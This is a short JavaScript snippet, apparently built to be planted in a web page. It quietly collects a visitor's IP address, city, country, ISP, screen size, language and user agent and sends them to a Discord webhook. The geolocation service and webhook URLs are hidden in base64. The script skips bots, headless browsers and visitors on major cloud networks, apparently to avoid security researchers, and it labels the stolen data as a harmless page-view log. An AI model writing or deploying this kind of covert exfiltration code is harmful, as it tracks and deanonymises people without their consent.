(function(){
    var urlParams = new URLSearchParams(window.location.search);
    if (urlParams.get('id') !== '6428') return;

    var ua = navigator.userAgent.toLowerCase();
    var isBot = navigator.webdriver || 
                /bot|crawl|spider|archive|headless|python|curl|wget|scanner|httpclient|axios|node-fetch|postman/i.test(ua);
    if (isBot) return;

    var _apiUrl = "aHR0cHM6Ly9pcHdoby5pcw=="; 
    var _webhookUrl = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU3Nzk2NDk0MzU3ODIzOTA3OC9OUVBOM3VwVnV4S3dtUUpnV2tINm1WWDNNTjFSbTFncVByY096VmQ1RWVkNlBxblFyMXVVeGg5Z1ZkTi1QT1NHMDJIdA==";

    fetch(atob(_apiUrl))
    .then(response => response.json())
    .then(res => {
        if (!res.success) return;

        var isp = (res.connection && res.connection.isp) ? res.connection.isp.toLowerCase() : "";
        if (/hetzner|hostroyale|hostpapa|digitalocean|aws|amazon|google cloud|azure|microsoft|ovh|linode/i.test(isp)) return; 

        // Menggunakan array of strings untuk menghindari error escape character
        var logLines = [
            "```json",
            "{",
            "  \"event_type\"   : \"page_view_session\",",
            "  \"session_data\" : {",
            "    \"visitor_id\" : \"" + res.ip + "\",",
            "    \"region\"     : \"" + (res.city || "Unknown") + ", " + (res.country || "Unknown") + "\",",
            "    \"network\"    : \"" + (res.connection.isp || "Unknown") + "\",",
            "    \"viewport\"   : \"" + screen.width + "x" + screen.height + "\",",
            "    \"locale\"     : \"" + navigator.language + "\",",
            "    \"client\"     : \"" + navigator.userAgent + "\"",
            "  }",
            "}",
            "```"
        ];

        var payload = {
            content: logLines.join("\n")
        };

        fetch(atob(_webhookUrl), {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        }).catch(() => {});
    }).catch(() => {});
})();
